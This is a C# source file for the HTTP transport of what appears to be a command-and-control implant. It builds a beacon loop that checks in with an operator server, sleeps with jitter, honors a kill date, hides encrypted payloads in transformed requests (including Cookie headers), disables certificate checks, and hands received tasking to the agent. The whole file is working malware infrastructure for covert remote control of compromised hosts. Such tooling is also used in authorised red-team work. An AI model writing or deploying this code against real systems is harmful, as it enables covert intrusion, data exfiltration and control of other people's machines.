using System.Net;
using System.Text;
using System.Text.Json;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;

namespace Agent.Profiles
{
    public class HttpxProfile : IProfile
    {
        private const int ProxyBurstPollMs = 100;
        private const int CheckinMaxAttempts = 3;

        public string Name => "httpx";

        private readonly IAgentConfig _agentConfig;
        private readonly ICryptoManager _crypt;
        private readonly ILogger _logger;
        private readonly IMessageManager _messageManager;
        private readonly HttpxRequestBuilder _requestBuilder;
        private readonly HttpClient _client;
        private readonly int _maxAttempts;
        private readonly int _retryDelayMs;

        private int _currentAttempt;
        private bool _pendingIsPollOnly;
        private CancellationTokenSource _cancellationTokenSource = new();

        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs>? SetTaskingReceived;

        public HttpxProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, HttpxProfileConfig.Default)
        {
        }

        internal HttpxProfile(
            IAgentConfig config,
            ICryptoManager crypto,
            ILogger logger,
            IMessageManager messageManager,
            HttpxProfileConfig profileConfig,
            HttpMessageHandler? handler = null,
            int maxAttempts = 10,
            int retryDelayMs = 1000,
            Func<int, int>? randomNext = null)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            _agentConfig = config;
            _crypt = crypto;
            _logger = logger;
            _messageManager = messageManager;
            _requestBuilder = new HttpxRequestBuilder(profileConfig, randomNext);
            _maxAttempts = maxAttempts;
            _retryDelayMs = retryDelayMs;

            HttpMessageHandler effectiveHandler = handler ?? CreateDefaultHandler(profileConfig);
            _client = new HttpClient(effectiveHandler);
        }

        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            string payload = JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin);
            for (int attempt = 0; attempt < CheckinMaxAttempts; attempt++)
            {
                string res = await SendAsync(payload, isPollOnly: false);
                CheckinResponse? parsed = TryParseCheckinResponse(res);
                if (parsed is not null)
                {
                    return parsed;
                }

                if (attempt + 1 < CheckinMaxAttempts && !await DelayCancelableAsync(_retryDelayMs))
                {
                    break;
                }
            }

            return new CheckinResponse { status = "failed" };
        }

        public async Task StartBeacon()
        {
            HasBeaconFailed = false;
            _currentAttempt = 0;
            _cancellationTokenSource.Dispose();
            _cancellationTokenSource = new CancellationTokenSource();

            while (!_cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (_agentConfig.killDate <= DateTime.Now)
                {
                    StopBeacon();
                    break;
                }

                if (!await WaitBeforeBeaconTickAsync())
                {
                    break;
                }

                await ExecuteBeaconTickAsync();
            }
        }

        public bool StopBeacon()
        {
            _cancellationTokenSource.Cancel();
            return true;
        }

        internal async Task<string> SendAsync(string json, bool isPollOnly)
        {
            try
            {
                string encrypted = _crypt.Encrypt(json);
                if (string.IsNullOrEmpty(encrypted))
                {
                    _requestBuilder.RecordFailure();
                    return string.Empty;
                }

                (HttpxVariationConfig variation, byte[] transformed) =
                    _requestBuilder.PreparePayload(Encoding.UTF8.GetBytes(encrypted), isPollOnly);

                using HttpRequestMessage request = _requestBuilder.BuildRequest(variation, transformed);
                using HttpResponseMessage response = await _client.SendAsync(request, _cancellationTokenSource.Token);

                if (response.StatusCode != HttpStatusCode.OK)
                {
                    _requestBuilder.RecordFailure();
                    return string.Empty;
                }

                byte[] responseBytes = await response.Content.ReadAsByteArrayAsync(_cancellationTokenSource.Token);
                byte[] unwrappedBytes = HttpxTransforms.ReverseServerTransforms(responseBytes, variation.ServerTransforms);
                string decrypted = _crypt.Decrypt(Encoding.UTF8.GetString(unwrappedBytes));
                if (string.IsNullOrEmpty(decrypted))
                {
                    _requestBuilder.RecordFailure();
                    return string.Empty;
                }

                _requestBuilder.RecordSuccess();
                return decrypted;
            }
            catch (Exception ex)
            {
                _logger.Debug($"[httpx] Send error: {ex.Message}");
                _requestBuilder.RecordFailure();
                return string.Empty;
            }
        }

        private async Task<bool> WaitBeforeBeaconTickAsync()
        {
            try
            {
                int sleepMs = Misc.GetSleep(_agentConfig.sleep, _agentConfig.jitter) * 1000;
                if (_messageManager.GetPendingOutboundPayload() is not null)
                {
                    await Task.Delay(Math.Max(ProxyBurstPollMs, sleepMs), _cancellationTokenSource.Token);
                    return true;
                }

                int waitMs = _messageManager.HasActiveProxyTraffic()
                    ? Math.Min(sleepMs, ProxyBurstPollMs)
                    : sleepMs;
                if (waitMs > 0)
                {
                    await _messageManager.WaitForProxyDataAsync(TimeSpan.FromMilliseconds(waitMs), _cancellationTokenSource.Token);
                }

                return true;
            }
            catch (OperationCanceledException)
            {
                return false;
            }
        }

        private async Task ExecuteBeaconTickAsync()
        {
            try
            {
                if (_messageManager.GetPendingOutboundPayload() is null)
                {
                    _pendingIsPollOnly = !_messageManager.HasResponses();
                    _messageManager.SetPendingOutboundPayload(_messageManager.GetAgentResponseString());
                }

                string responseString = await SendAsync(_messageManager.GetPendingOutboundPayload()!, _pendingIsPollOnly);
                if (string.IsNullOrEmpty(responseString))
                {
                    RecordBeaconFailure();
                    return;
                }

                GetTaskingResponse? gtr = JsonSerializer.Deserialize(responseString, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                if (gtr is null)
                {
                    RecordBeaconFailure();
                    return;
                }

                _messageManager.SetPendingOutboundPayload(null);
                _currentAttempt = 0;
                SetTaskingReceived?.Invoke(this, new TaskingReceivedArgs(gtr));
            }
            catch (Exception ex)
            {
                _logger.Debug($"[httpx] Beacon error: {ex.Message}");
                RecordBeaconFailure();
            }
        }

        private void RecordBeaconFailure()
        {
            _currentAttempt++;
            if (_currentAttempt >= _maxAttempts)
            {
                HasBeaconFailed = true;
                _cancellationTokenSource.Cancel();
            }
        }

        private CheckinResponse? TryParseCheckinResponse(string response)
        {
            if (string.IsNullOrEmpty(response))
            {
                return null;
            }

            try
            {
                return JsonSerializer.Deserialize(response, CheckinResponseJsonContext.Default.CheckinResponse);
            }
            catch (Exception ex)
            {
                _logger.Debug($"[httpx] Failed to parse checkin response: {ex.Message}");
                return null;
            }
        }

        private async Task<bool> DelayCancelableAsync(int delayMs)
        {
            try
            {
                await Task.Delay(delayMs, _cancellationTokenSource.Token);
                return true;
            }
            catch (OperationCanceledException)
            {
                return false;
            }
        }

        private static HttpClientHandler CreateDefaultHandler(HttpxProfileConfig profileConfig)
        {
            var handler = new HttpClientHandler
            {
                // Disable CookieContainer so manual Cookie headers carrying C2 payloads are sent verbatim.
                UseCookies = false,
                ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator,
            };

            string proxyAddress = BuildProxyAddress(profileConfig.ProxyHost, profileConfig.ProxyPort);
            if (!string.IsNullOrEmpty(proxyAddress) && proxyAddress != ":")
            {
                handler.Proxy = new WebProxy { Address = new Uri(proxyAddress) };
                if (!string.IsNullOrEmpty(profileConfig.ProxyUser) && !string.IsNullOrEmpty(profileConfig.ProxyPass))
                {
                    handler.DefaultProxyCredentials = new NetworkCredential(profileConfig.ProxyUser, profileConfig.ProxyPass);
                }
            }

            return handler;
        }

        private static string BuildProxyAddress(string proxyHost, string proxyPort)
        {
            if (string.IsNullOrEmpty(proxyHost))
            {
                return string.Empty;
            }

            return string.IsNullOrEmpty(proxyPort) ? proxyHost : $"{proxyHost}:{proxyPort}";
        }
    }
}
